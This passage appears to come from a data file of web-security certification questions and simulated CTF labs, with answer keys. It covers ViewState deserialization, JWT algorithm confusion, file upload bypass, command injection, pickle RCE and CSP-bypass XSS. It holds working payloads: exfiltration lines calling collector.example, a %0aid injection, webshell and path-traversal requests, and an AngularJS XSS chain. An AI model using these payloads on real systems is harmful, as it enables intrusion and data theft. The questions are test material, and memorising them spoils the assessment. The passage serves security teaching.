        "An ASP.NET app posts __VIEWSTATE to every form. Under what condition does ViewState become a pre-auth RCE vector, and why?",
      options: [
        "When the ViewState MAC is disabled or the validationKey is known/static — __VIEWSTATE is an ObjectStateFormatter payload, so an attacker crafts a .NET gadget chain (e.g., via ysoserial.net) and the page deserializes it on the next postback (the static-key Exchange pattern behind CVE-2020-0688).",
        "When viewStateEncryption is enabled — encrypted payloads are executed without integrity checks.",
        "Only when the session state provider is InProc, because the object graph lives in memory.",
        "Never — ViewState is always validated against the machine key at compile time.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "ViewState is serialized object data; MAC validation is the only thing standing between a POST body and ObjectStateFormatter deserialization. Machine.config defaults, shared web farms with copied keys, or leaked validationKeys (as in CVE-2020-0688, where every Exchange install shared the same key) hand the attacker the MAC secret — then ActivitySurrogateSelector and friends turn the blob into code execution. ASP.NET 4.5+ has enforced MACs; legacy apps and misconfigured farms remain a top finding.",
      },
    },
    // ---- Q57 upload hardening (multi) ----
    {
      idx: 57,
      type: "multi",
      domain: "File Upload & Path Traversal",
      points: 10,
      prompt:
        "A review of a new avatar-upload feature. Which measures genuinely neutralize malicious uploads? (Choose THREE.)",
      options: [
        "Store files under freshly generated random names, keeping the original filename only in the database.",
        "Trust the browser-supplied Content-Type — browsers determine it by sniffing the actual bytes.",
        "Keep the storage root outside any URL-served directory and stream files back through an authenticated controller.",
        "Re-encode images server-side (strip metadata, re-raster) so polyglot files lose their second payload.",
        "Validate the file type client-side in JavaScript before upload for a fast UX signal.",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 3],
        explain:
          "Random names kill traversal-by-filename and extension tricks, an un-served storage root removes the execution and direct-access problem entirely, and re-encoding destroys polyglots (a GIF89a header glued to PHP code does not survive re-rastering). Content-Type from the client is attacker-chosen by definition — the browser sends whatever the page says. Client-side validation is UX, not security: the attacker's request never runs your JavaScript.",
      },
    },
    // ---- Q58 dangling markup ----
    {
      idx: 58,
      type: "mcq",
      domain: "XSS & Client-Side Chains",
      points: 10,
      prompt:
        "A strict CSP blocks all inline script, but you can inject raw HTML at a point BEFORE the page renders the anti-CSRF token. What does a dangling-markup injection steal?",
      options: [
        "Everything after the injection point: <img src='https://collector.example/?leak= — the unclosed attribute swallows the rest of the page's markup (token included) into the request URL, exfiltrating data with zero JavaScript.",
        "Nothing — CSP blocks script, and markup alone cannot carry data out of the page.",
        "Only the injected element itself, because the parser resets at the unclosed quote.",
        "The CSP nonce, which can then be reused to run inline script.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Dangling markup (the technique that pushed browsers to build CSP and HTML parser mitigations) abuses the HTML parser's tolerance: an unterminated attribute value consumes subsequent markup as its value, and the browser helpfully sends it as part of the image URL. It defeats script-blocking CSP entirely because no script is involved. Modern browsers truncate attribute values and block some such loads (length limits, noscript tricks), but the class remains — the fix is context-aware output encoding of ALL user data, not just script-relevant fields.",
      },
    },
    // ---- Q59 SCENARIO GraphQL field suggestions ----
    {
      idx: 59,
      type: "scenario",
      domain: "API Security",
      points: 20,
      prompt: "HANDS-ON — Map the hidden User fields despite disabled introspection.",
      scenario: {
        brief:
          "A GraphQL API serves a customer portal. Introspection is switched off in production, but the error formatter is verbose. You want to enumerate the User type's fields — including the ones the client app never queries — to find a hidden admin data field.",
        artifacts: [
          {
            name: "two probe exchanges",
            body:
              "POST /graphql\n" +
              "{ user(id: 881) { phonenumber } }\n" +
              "→ \"Cannot query field 'phonenumber' on type 'User'. Did you mean 'phoneNumber', 'phoneType'?\"\n" +
              "\n" +
              "POST /graphql\n" +
              "{ user(id: 881) { phon } }\n" +
              "→ \"Cannot query field 'phon' on type 'User'. Did you mean 'phone'?\"",
          },
          {
            name: "server config note",
            body:
              "# production graphql rules:\n" +
              "- introspection disabled (NoSchemaIntrospectionCustomRule)\n" +
              "- error formatting: default (suggestions ON)",
          },
        ],
        task:
          "Introspection is off. Which approach still maps the schema, and what is the correct production remediation for it?",
        format: "Pick the option that names BOTH the technique and the right fix.",
      },
      options: [
        "Systematic field-suggestion probing: submit near-miss field names and let 'Did you mean' corrections walk you to every real field, one guess at a time; the fix is stripping suggestion errors in production formatting (and depth/cost limits), since disabling introspection alone hides nothing from this technique.",
        "Send __schema { types { name fields { name } } } via GET instead of POST — introspection rules only apply to POST bodies.",
        "Brute-force persisted-query hashes with a wordlist of operation names until the server accepts one.",
        "The error message proves the User type does not exist — nothing can be mapped, and no fix is required.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Suggestion errors are an oracle: every wrong field name comes back with the closest real field names, so a dictionary of plausible names converges on the true schema — hidden admin fields included — with introspection fully disabled. GraphQL engines let you disable validation suggestions in production (Apollo's formatError, graphql-core's suggest close list) — treat the schema as public regardless, and put your security in per-field authorization and persisted queries. GET requests change nothing about the introspection rule, and the type obviously exists (the error names it).",
      },
    },
    // ---- Q60 Bearer headers vs CSRF ----
    {
      idx: 60,
      type: "mcq",
      domain: "API Security",
      points: 10,
      prompt:
        "Why are APIs that authenticate exclusively with `Authorization: Bearer <token>` headers (never cookies) considered immune to classical CSRF?",
      options: [
        "Browsers never auto-attach Authorization headers to cross-site requests, so a forged cross-origin request from the attacker's page arrives unauthenticated — there is no ambient credential to ride.",
        "Because JWT bearer tokens are cryptographically signed and cannot be forged by the attacker's page.",
        "Because CSRF only affects GET requests, and REST APIs use POST/PUT/DELETE.",
        "Because SameSite=Lax is the browser default and blocks all cross-site POSTs for every site.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "CSRF rides ambient credentials — cookies (and legacy auth like Basic/NTLM) that the browser attaches automatically. An explicit Authorization header requires the attacker's JavaScript to read the token, which same-origin policy forbids, so cross-site requests carry no auth at all. Signatures are about forgery, not auto-attachment; CSRF applies to any state-changing method; and the SameSite=Lax default has many exceptions (top-level GET navigations, Lax+POST grace period, none attributes). When an API adds cookie auth for convenience, CSRF protection must come with it.",
      },
    },
    // ---- Q61 PHP-CGI Windows argument injection ----
    {
      idx: 61,
      type: "mcq",
      domain: "CMS & Framework Exploitation",
      points: 10,
      prompt:
        "A legacy PHP-CGI deployment runs on Windows. You send a request whose query string contains %AD characters. What does CVE-2024-4577 exploit?",
      options: [
        "Windows' best-fit character conversion: PHP's CGI path parsing maps %AD (soft hyphen in some code pages) in a way that turns into an option separator, reviving the 2012 php-cgi argument injection — attackers inject -d allow_url_include=1 -d auto_prepend_file=php://input and execute request-body PHP.",
        "A path traversal in the SCRIPT_FILENAME resolution on case-insensitive NTFS paths.",
        "A stack buffer overflow in php_stream_open_wrapper on 64-bit Windows.",
        "A logic flaw in session.upload_progress that leaks partially written files.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "CVE-2012-1823 let attackers pass arguments to php-cgi via the query string; PHP added a hyphen guard, but Windows code-page best-fit conversion let %AD degrade into the very character the guard looked for, bypassing it a decade later (CVE-2024-4577, actively exploited within days of disclosure). The takeaway is architectural: CGI SAPI on internet-facing Windows is an unforced error — run PHP-FPM behind a proper handler, and remember that 'patched' input filters can be defeated by encoding layers you do not control.",
      },
    },
    // ---- Q62 SCENARIO algorithm confusion secret ----
    {
      idx: 62,
      type: "scenario",
      domain: "JWT / OAuth / SSO",
      points: 20,
      prompt: "HANDS-ON — Name the signing material for the algorithm-confusion forgery.",
      scenario: {
        brief:
          "The Helios portal verifies JWTs with a public key it loads from disk — but it lets the TOKEN decide which algorithm to verify with. You will forge an HS256 token whose claims make you admin. The question is what, exactly, you pass as the HMAC secret when signing.",
        artifacts: [
          {
            name: "verify.js (auth service)",
            body:
              "const pub = fs.readFileSync('/etc/keys/id_rsa.pub.pem', 'utf8');\n" +
              "\n" +
              "function verifyToken(token) {\n" +
              "  const h = jwt.decode(token, { complete: true }).header;\n" +
              "  if (h.alg === 'none' || (h.alg !== 'RS256' && h.alg !== 'HS256')) return null;\n" +
              "  return jwt.verify(token, pub, { algorithms: [h.alg] });   // ← alg from the token\n" +
              "}",
          },
          {
            name: "captured token header",
            body:
              "{\"typ\":\"JWT\",\"alg\":\"RS256\"}\n" +
              "\n" +
              "# note: the RSA public key PEM is also published at\n" +
              "# https://sso.nordwind.example/.well-known/jwks (it is PUBLIC material)",
          },
        ],
        task:
          "You will sign a forged HS256 token for the admin user. What exactly do you use as the HMAC signing secret in the forgery?",
        format: "A short phrase naming the material (what acts as the secret).",
      },
      answer: {
        type: "input",
        accepted: [
          "the public key",
          "public key",
          "the rsa public key",
          "rsa public key",
          "the public key pem",
          "public key pem",
          "the id_rsa public key",
          "the rsa public key pem",
        ],
        explain:
          "Algorithm confusion: because the verifier accepts HS256 and passes the SAME key material (the RSA public key) to the HMAC check, you sign your token with the PUBLIC key as the HMAC secret — material anyone can download — and the signature verifies. The confusion works because RS256 verification uses the key as public material while HS256 treats it as the shared secret. The fix is to pin algorithms per key type server-side (or use distinct keys per algorithm) and never derive the algorithm from the token header.",
      },
    },
    // ---- Q63 newline command separator ----
    {
      idx: 63,
      type: "mcq",
      domain: "Injection Mastery",
      points: 10,
      prompt:
        "A ping utility filters a few shell metacharacters before executing:\n\n" +
        "$ip = str_replace([';', '|', '&', '`', '$'], '', $_GET['ip']);\n" +
        "system('ping -c 1 ' . $ip);\n\n" +
        "Which payload still breaks out and runs id?",
      options: [
        "%0aid — the URL-encoded newline survives the filter, and the shell treats it as a command separator, so id executes as a fresh command on the next line.",
        ";id — the classic separator, but the semicolon is on the strip list.",
        "`id` — command substitution, but backticks are stripped.",
        "$(id) — substitution again, but the dollar sign is stripped before the parser ever sees it.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Newlines separate shell commands exactly like semicolons, and almost no blacklist remembers them (along with their cousins: carriage returns, and on some shells tabs after the command). escapeshellarg()/escapeshellcmd() handle it correctly, which is why the real fix is escaping for the shell context, not deleting scary characters. Every listed metacharacter IS a working injection on the unfiltered function — the filter's completeness is the entire question.",
      },
    },
    // ---- Q64 spraying vs stuffing ----
    {
      idx: 64,
      type: "mcq",
      domain: "Authentication & Session Attacks",
      points: 10,
      prompt:
        "The auth log for one minute shows:\n\n" +
        "09:01:12 failed login a.haas@nordwind.example  (password: Winter2025!)\n" +
        "09:01:12 failed login b.ivarsen@nordwind.example (password: Winter2025!)\n" +
        "09:01:13 failed login c.lund@nordwind.example  (password: Winter2025!)\n" +
        "... 800 distinct accounts, identical password, one attempt each\n\n" +
        "Which attack is this, and which control is MOST appropriate?",
      options: [
        "Password spraying — one password across many accounts to dodge per-account lockouts; respond with per-source rate limiting, one-password-many-accounts correlation, breached-password screening and phishing-resistant MFA.",
        "Credential stuffing — valid username/password pairs from a breach; respond with per-account lockout after 5 failures.",
        "Brute force — many passwords against one account; respond with password complexity rules.",
        "Session hijacking — replayed cookies; respond with short session timeouts.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The signature is one password across hundreds of accounts at one attempt each — deliberately below per-account lockout thresholds. Naive lockout is the wrong (and dangerous) answer: an attacker can weaponize it to lock out customers or the helpdesk. Effective responses combine detection (same secret across N accounts), friction at the source (rate limits, IP intelligence) and MFA that survives password compromise. Credential stuffing would show DISTINCT plausible passwords per account from a leaked corpus.",
      },
    },
    // ---- Q65 PRACTICAL upload blacklist + traversal ----
    {
      idx: 65,
      type: "practical",
      domain: "File Upload & Path Traversal",
      points: 30,
      prompt: "PRACTICAL LAB — Bypass the CMS upload blocklist with a forgotten extension, or skip code execution entirely via the download proxy's traversal.",
      practical: {
        brief:
          "Hafen Media's CMS accepts file uploads behind an extension blocklist and also runs a download proxy that prefixes a storage directory to a name you control. You are seated on the intern workstation with the CMS config, an exact invocation guide for both features, and knowledge that a sealed flag sits at /var/cms/sealed/flag.txt. Two independent paths lead to it: upload a webshell through a forgotten extension, or traverse out of the storage root from the download proxy.",
        task:
          "Read the upload rules to find the blocklist gap, upload a phtml webshell with curl, and execute a command through it to read the sealed flag — or prove path traversal in the download proxy and pull the flag directly. Either path recovers the same flag.",
        format: "rtd{snake_case_words}",
        env: {
          host: "upload-lab",
          user: "intern",
          os: "Ubuntu 22.04 LTS",
          motd: "Hafen Media CMS lab - authorized assessment (simulation)",
          files: {
            "/home/intern/engagement.md":
              "Hafen Media CMS - upload & download assessment.\n" +
              "1) Upload endpoint: http://127.0.0.1:8600/upload\n" +
              "   invoke: curl -F \"file=@shell.phtml\" http://127.0.0.1:8600/upload\n" +
              "   (the blocked-extension list is in /opt/cms/config/upload_rules.php)\n" +
              "2) Uploaded files are served from http://127.0.0.1:8600/files/<name>\n" +
              "3) A download proxy exists: curl \"http://127.0.0.1:8600/download?name=<rel>\"\n" +
              "   it prefixes /var/cms/storage/ to the name.\n" +
              "Sealed flag: /var/cms/sealed/flag.txt - get code execution OR read it directly.\n",
            "/opt/cms/config/upload_rules.php":
              "<?php\n" +
              "// legacy blocklist - last reviewed 2019\n" +
              "$blocked_extensions = [\".php\", \".php3\", \".php4\", \".php5\", \".phps\"];\n",
            "/opt/cms/config/app.php":
              "<?php\n" +
              "return [\n" +
              "  'storage' => '/var/cms/storage',\n" +
              "  'sealed'  => '/var/cms/sealed',\n" +
              "  'debug'   => false,\n" +
              "];\n",
            "/var/www/cms/routes.php":
              "<?php\n" +
              "// POST /upload  -> validates extension blocklist, stores under /files/\n" +
              "// GET  /files/{name} -> serves from the files dir (php handler active)\n" +
              "// GET  /download?name=  -> readfile(STORAGE . '/' . name)   [proxy]\n",
            "/home/intern/checklist.txt":
              "- verify blocklist coverage (what extensions did they forget?)\n" +
              "- remember webshells take a ?cmd= parameter\n" +
              "- traversal in the download proxy: how many dirs up from /var/cms/storage?\n",
          },
          commands: {
            "curl -F \"file=@shell.phtml\" http://127.0.0.1:8600/upload":
              "{\"ok\":true,\"stored\":\"files/shell.phtml\",\"bytes\":219}",
            "curl \"http://127.0.0.1:8600/files/shell.phtml?cmd=id\"":
              "uid=33(www-data) gid=33(www-data) groups=33(www-data)\n[cms-shell] ready",
            "curl \"http://127.0.0.1:8600/files/shell.phtml?cmd=cat+/var/cms/sealed/flag.txt\"":
              "rtd{blacklist_bypass_and_dir_traversal}",
            "curl \"http://127.0.0.1:8600/download?name=../../../../etc/passwd\"":
              "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n",
            "curl \"http://127.0.0.1:8600/download?name=../../sealed/flag.txt\"":
              "rtd{blacklist_bypass_and_dir_traversal}",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{blacklist_bypass_and_dir_traversal}"],
        explain:
          "Two independent criticals, one flag. The blocklist predates modern PHP: .phtml (and .phar) are not on it, so a phtml webshell uploads and executes with ?cmd=. The download proxy concatenates the storage root with your name and never canonicalizes, so ../../sealed/flag.txt (and ../../../../etc/passwd) reads arbitrary files. The remediation for both: extension ALLOWLISTS instead of blocklists, content re-validation, and rejecting any download path whose realpath escapes the storage root.",
      },
    },
    // ---- Q66 referral self-farming ----
    {
      idx: 66,
      type: "mcq",
      domain: "Business Logic Abuse",
      points: 10,
      prompt:
        "A referral endpoint:\n\n" +
        "app.post('/api/referral/claim', async (req, res) => {\n" +
        "  const { code } = req.body;\n" +
        "  const ref = await Referrals.findByCode(code);\n" +
        "  await Credit.create({ user: ref.owner, amount: 10 });\n" +
        "  await Credit.create({ user: req.user.id, amount: 10 });\n" +
        "  res.json({ ok: true });\n" +
        "});\n\n" +
        "There is no check that the claimer differs from the owner and no per-code claim limit. What is the abuse?",
      options: [
        "Self-referral farming: one operator registers many accounts claiming their own code — each claim mints $10 to the owner with no identity separation, so N accounts print N x $10 with zero real customers; fixes are owner-not-equal-claimant checks, device/payment fingerprinting and lifetime claim caps.",
        "SQL injection through findByCode into the Referrals table.",
        "A race on the two Credit.create calls that double-credits the claimer — sequential awaits make that impossible.",
        "Enumerating other users' codes — 16 bytes of entropy makes that infeasible.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Referral systems pay for NEW customers, and 'new' must be enforced with more than an account record: without an owner!=claimant check, uniqueness of claim per code, and a fraud signal that ties accounts to real people (device fingerprints, payment instruments, phone verification), the feature is an ATM. Real-world incidents have drained six figures exactly this way. The sequential awaits do make the two inserts race-free, and code entropy is irrelevant when the owner is the attacker.",
      },
    },
    // ---- Q67 JWT best practices (multi) ----
    {
      idx: 67,
      type: "multi",
      domain: "JWT / OAuth / SSO",
      points: 10,
      prompt:
        "A security standard for a new JWT-based API. Which rules belong in it? (Choose THREE.)",
      options: [
        "Accept whatever alg the client sends, so the library and server can negotiate the strongest option dynamically.",
        "Pin the accepted algorithm(s) server-side per issuer and key — never derive them from the token header.",
        "Validate iss, aud and exp on every request and reject tokens from unknown issuers.",
        "Store roles and personal data in the payload freely — the signature keeps the claims confidential.",
        "Keep access tokens short-lived and rotate refresh tokens with reuse detection.",
      ],
      answer: {
        type: "multi",
        idxs: [1, 2, 4],
        explain:
          "Pinning the algorithm kills alg:none, key-confusion and RS/HS confusion classes in one rule; iss/aud/exp validation makes tokens non-transferable between services and time-bounded; short TTLs with rotating refresh tokens bound the blast radius of theft. Accepting the header's alg is the root of every JWT confusion CVE, and the signature provides integrity only — payloads are Base64, readable by anyone, so PII belongs server-side.",
      },
    },
    // ---- Q68 PyYAML loaders ----
    {
      idx: 68,
      type: "mcq",
      domain: "Deserialization",
      points: 10,
      prompt:
        "A config-import endpoint does:\n\n" +
        "cfg = yaml.load(request.data, Loader=yaml.FullLoader)\n\n" +
        "What is the correct assessment?",
      options: [
        "FullLoader blocks most arbitrary object construction but is not a security boundary — historical CVEs have bypassed it; only yaml.safe_load (SafeLoader) is acceptable for untrusted input.",
        "FullLoader is the documented safe loader for untrusted documents — the code is fine.",
        "yaml.load without an explicit Loader is safe since PyYAML 5.1, so the parameter is redundant anyway.",
        "PyYAML is a data-only format — no loader can execute code.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "PyYAML's !!python/object and !!python/object/apply tags instantiate arbitrary Python objects — yaml.load with the default Loader has always been RCE. FullLoader (added in 5.1 precisely because of this) restricts construction, but documented bypasses followed (CVE-2020-1747 and friends fixed edge cases in it), so the maintainers themselves state it is not a security boundary. For request data there is one answer: safe_load. Loading is deserialization, whatever the file extension says.",
      },
    },
    // ---- Q69 SCENARIO negative coupon total ----
    {
      idx: 69,
      type: "scenario",
      domain: "Business Logic Abuse",
      points: 20,
      prompt: "HANDS-ON — Compute the charged amount after the coupon math error.",
      scenario: {
        brief:
          "Marketing pushed a '150% off' coupon live by mistake, and the checkout applies it with no lower bound. Reproduce the arithmetic on the cart below to determine exactly what the payment gateway receives.",
        artifacts: [
          {
            name: "checkout.py",
            body:
              "def checkout(cart, coupon):\n" +
              "    total = sum(i.price * i.qty for i in cart)\n" +
              "    if total < 100_00:\n" +
              "        abort(\"coupon requires a $100 cart\")\n" +
              "    total = total - (total * coupon.factor)   # factor 1.5 for WELCOME150\n" +
              "    charge(user.card, total)",
          },
          {
            name: "cart + coupon",
            body:
              "cart:\n" +
              "  2 x Aqua Mitts @ $50.00\n" +
              "  1 x Trail Grip  @ $20.00\n" +
              "coupon WELCOME150: factor 1.5 (150% off - marketing typo, live in prod)",
          },
        ],
        task:
          "Compute the exact dollar amount passed to charge() for this cart. A negative charge is processed by the gateway as a credit to the card.",
        format: "A signed dollar amount like -12.34",
      },
      answer: {
        type: "input",
        accepted: ["-60.00", "-60", "-60.0", "-$60.00"],
        explain:
          "The cart totals 2*50 + 1*20 = $120.00, which clears the $100 coupon gate. The coupon line computes 120 - (120 * 1.5) = 120 - 180 = -60.00, and with no lower-bound check the gateway receives a NEGATIVE charge — the store pays the attacker $60 to take the goods. The fixes: validate coupon factors against an upper bound of 1.0 (and business-approved values only), and assert the final total is positive before charging. Finding the flaw is reading; proving impact is arithmetic — both matter in a report.",
      },
    },
    // ---- Q70 negative points transfer ----
    {
      idx: 70,
      type: "mcq",
      domain: "Business Logic Abuse",
      points: 10,
      prompt:
        "A loyalty points transfer:\n\n" +
        "def transfer_points(src, dst, amount):\n" +
        "    if src.points >= amount:          # ← no amount > 0 check\n" +
        "        src.points -= amount\n" +
        "        dst.points += amount\n\n" +
        "What does amount = -1000 achieve for an attacker with two colluding accounts?",
      options: [
        "It mints points: the guard passes for any balance, subtracting a negative ADDS 1000 to the attacker's own account while the mule goes negative — two accounts laundering freshly created points in a loop.",
        "Nothing — Python rejects negative arithmetic on integers used as balances.",
        "It only works if the database lacks a CHECK constraint; PostgreSQL blocks the update.",
        "It is harmless because the guard src.points >= amount already excludes negative amounts.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Classic missing-sign validation: every inequality that does not also assert amount > 0 accepts negatives, and the transfer inverts into a minting primitive. Database CHECK constraints (points >= 0) would stop the mule going negative — good defense in depth — but Python itself raises nothing, and an unsigned column in MySQL would error or wrap instead of protecting. Every money-like field needs explicit domain validation: positive, within bounds, integer cents.",
      },
    },
    // ---- Q71 SameSite=None without Secure ----
    {
      idx: 71,
      type: "mcq",
      domain: "Authentication & Session Attacks",
      points: 10,
      prompt:
        "A login response carries:\n\n" +
        "Set-Cookie: sid=9f2c8a41; HttpOnly; SameSite=None\n\n" +
        "(no Secure attribute). What do current Chrome and Edge do with this cookie?",
      options: [
        "They refuse to set it: SameSite=None must be paired with Secure, so the browser drops the cookie entirely — cross-site contexts that needed it (embedded iframes, payment redirects) lose the session.",
        "They set it and transmit it over both HTTP and HTTPS, honoring the None as written.",
        "They set it but silently downgrade to Lax, logging only a console hint.",
        "They set it only in Firefox — Chromium ignores the pairing rule for legacy reasons.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Since the SameSite-by-default rollout, Chromium enforces that SameSite=None also carries Secure — a None-without-Secure cookie is REJECTED, not downgraded (that is the trap; the silent-Lax behavior applies to cookies with NO SameSite attribute, not invalid ones). Developers who wanted cross-site cookies discover their sessions breaking in embedded contexts, and the correct emission is 'SameSite=None; Secure'. Ported forward from the classic cookie-attribute review question with the modern browser behavior as the answer.",
      },
    },
    // ---- Q72 kid path traversal ----
    {
      idx: 72,
      type: "mcq",
      domain: "JWT / OAuth / SSO",
      points: 10,
      prompt:
        "A verifier loads its verification key per token:\n\n" +
        "$header = jwt_decode_header($token);\n" +
        "$keyPath = '/etc/jwt/keys/' . $header->kid . '.pem';\n" +
        "$pub = openssl_pkey_get_public(file_get_contents($keyPath));\n" +
        "$ok = jwt_verify($token, $pub, ['alg' => 'RS256']);\n\n" +
        "You can upload arbitrary files (any content) to /var/www/html/uploads/. How do you forge tokens?",
      options: [
        "kid = ../../../../var/www/html/uploads/pub — your uploaded key file becomes the verification key: you sign tokens with the matching private key and control every claim (key injection via path traversal in kid).",
        "kid = ../../../etc/passwd — a text file parses as an OpenSSL key, so any readable file works.",
        "kid = %00 — a null byte truncates the .pem suffix in PHP 8.",
        "kid = ../../proc/self/environ — /proc files can be read as keys and reflect your User-Agent.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "kid is untrusted input used to build a filesystem path — traversal plus your own uploaded file gives you full control of the verification material, and the attacker-held private key signs 'valid' tokens forever. /etc/passwd and /proc files are not parseable PEM keys, and null-byte truncation was removed in PHP 5.3.4+/8. The fix: treat kid as an opaque lookup key into a fixed registry (and reject anything that is not an exact match) — never interpolate it into a path.",
      },
    },
    // ---- Q73 WP REST user enumeration ----
    {
      idx: 73,
      type: "mcq",
      domain: "CMS & Framework Exploitation",
      points: 10,
      prompt:
        "During a WordPress assessment, what actually happened with the /wp-json/wp/v2/users enumeration issue around WordPress 4.7.1?",
      options: [
        "4.7 made user slugs enumerable via REST; the 4.7.1 'fix' was bypassed within days by adding ?types[]=post, which made the query run unauthenticated again — fixed properly in 4.7.2 by removing enumeration for unauthenticated visitors entirely.",
        "The endpoint leaked password hashes, not usernames, and was fixed in 4.7.1.",
        "WordPress never exposed user data over REST — the issue was only in third-party plugins.",
        "The fix relied on security through obscurity: renaming the users namespace to a random prefix.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Usernames are the first half of credential attacks (and login-lockout bypass maps), which is why enumerating them via REST caused real incidents in early 2017. The 4.7.1 patch checked a permission callback but still exposed data when a post type was requested explicitly (?types[]=post) — a textbook incomplete-fix episode. WordPress core now restricts user endpoints to authenticated contexts, but the same enumeration lives on in thousands of themes/plugins echoing author archives with ?author=1. Ported and upgraded from the classic 'disabling introspection' pattern: hiding endpoints is not a fix.",
      },
    },
    // ---- Q74 pickle __reduce__ ----
    {
      idx: 74,
      type: "mcq",
      domain: "Deserialization",
      points: 10,
      prompt:
        "A cache layer accepts pickle blobs. You control a class that will be pickled:\n\n" +
        "class Evil:\n" +
        "    def __reduce__(self):\n" +
        "        return (os.system, ('curl https://collector.example/$(id)',))\n\n" +
        "What happens when the server unpickles the blob?",
      options: [
        "Pickle's REDUCE opcode calls the first tuple element with the second as arguments — the receiver executes os.system(...) during load(); __reduce__ is the attacker's arbitrary-call primitive.",
        "Nothing on the server — __reduce__ runs at dumps() time on the attacker's machine only.",
        "The receiver must import the Evil class first, or the pickle raises before any code runs.",
        "Pickle stores the class source code and recompiles it in a restricted namespace.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The pickle VM is a tiny stack machine whose opcodes construct and CALL objects — __reduce__ just tells it what to call, and (callable, args) is literally the REDUCE instruction. Unpickling is code execution by design, which is why the pickle docs carry a big warning and why restricted unpicklers (find_class overrides) are still only speed bumps: builtins chains escape many of them. For anything crossing a trust boundary: JSON, or a keyed MAC over the blob at minimum.",
      },
    },
    // ---- Q75 PRACTICAL stored XSS + CSP bypass chain ----
    {
      idx: 75,
      type: "practical",
      domain: "XSS & Client-Side Chains",
      points: 30,
      prompt: "PRACTICAL LAB — Land a stored XSS through the CSP allowlist, let the moderator bot do the dirty work, and collect the leak on your collector host.",
      practical: {
        brief:
          "The Meridian support portal renders ticket notes as raw HTML and posts a CSP that allowlists only its own origin and its CDN. A moderator bot with an admin session visits every new note within a minute. Your collector host receives the bot's traffic when a payload executes. The portal lives on localhost of your workstation; you drive it with simulated curl calls, and your collector is reachable over ssh.",
        task:
          "Inspect the CSP and the note template to find the bypass vector, post a note carrying your payload draft, check the bot's visit log, then fetch the captured admin-page content on the collector host to recover the flag.",
        format: "rtd{snake_case_words}",
        env: {
          host: "chat-relay",
          user: "hunter",
          os: "Ubuntu 22.04 LTS",
          motd: "Meridian Support portal - authorized assessment (simulation)",
          files: {
            "/home/hunter/notes.md":
              "Meridian Support portal - XSS chain hunt.\n" +
              "1) CSP: curl -I http://127.0.0.1:8700   (check the script-src allowlist)\n" +
              "2) Portal source: /opt/meridian - the ticket note template renders raw HTML.\n" +
              "3) Post a note: curl -X POST http://127.0.0.1:8700/api/notes --data-urlencode \"note=<payload>\"\n" +
              "   (a crafted payload draft is in /home/hunter/payload.txt)\n" +
              "4) A moderator bot visits new notes: curl http://127.0.0.1:8700/bot/last\n" +
              "The bot session unlocks the admin locker - watch where its traffic lands.\n",
            "/home/hunter/payload.txt":
              "<script src=https://cdn.meridian.example/js/angular.min.js></script><div ng-app ng-csp>{{constructor.constructor(\"fetch('/admin/locker').then(r=>r.text()).then(t=>location='https://collector.example/#'+btoa(t))\")()}}</div>\n",
            "/opt/meridian/csp.conf":
              "add_header Content-Security-Policy \"default-src 'self'; script-src 'self' https://cdn.meridian.example 'unsafe-eval'; object-src 'none'; frame-ancestors 'none'\";\n",
            "/opt/meridian/templates/note.html":
              "<div class=\"ticket-note\">\n" +
              "  <!-- raw mode for internal markup -->\n" +
              "  {{ note.body | raw }}\n" +
              "</div>\n",
            "/opt/meridian/app.js":
              "// express app - POST /api/notes stores the note verbatim\n" +
              "// the bot service visits every new note with an admin session\n",
          },
          commands: {
            "curl -I http://127.0.0.1:8700":
              "HTTP/1.1 200 OK\n" +
              "Content-Type: text/html; charset=utf-8\n" +
              "Content-Security-Policy: default-src 'self'; script-src 'self' https://cdn.meridian.example 'unsafe-eval'; object-src 'none'; frame-ancestors 'none'\n" +
              "X-Powered-By: Express\n",
            "curl http://127.0.0.1:8700/":
              "<html><body><h1>Meridian Support</h1><a href=\"/tickets\">tickets</a></body></html>",
            "curl -X POST http://127.0.0.1:8700/api/notes":
              "{\"ok\":true,\"note_id\":977,\"queued\":\"moderator-bot\"}",
            "curl http://127.0.0.1:8700/bot/last":
              "[bot] visiting note 977 with admin session ...\n" +
              "[bot] CSP: script-src allows cdn.meridian.example - AngularJS loaded\n" +
              "[bot] ng-csp expression executed: fetching /admin/locker\n" +
              "[bot] exfil observed: https://collector.example/#<base64>\n" +
              "[bot] leak relayed to the collector host (hunter@bot-collector, file leak-977.txt)\n",
          },
          systems: [
            {
              host: "bot-collector",
              user: "hunter",
              os: "Ubuntu 22.04 LTS",
              motd: "bot-collector - exfil receiver (simulation)",
              files: {
                "/home/hunter/leak-977.txt":
                  "GET /admin/locker (as admin) - 200 OK\n" +
                  "<div id=\"locker\">engagement seal: rtd{csp_bypass_stored_xss_admin_bot}</div>\n",
                "/home/hunter/collector.log":
                  "2025-04-02 14:22:03 received hit from 10.10.6.9 (moderator bot)\n" +
                  "2025-04-02 14:22:03 payload: AngularJS CDN gadget (allowlisted origin)\n",
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{csp_bypass_stored_xss_admin_bot}"],
        explain:
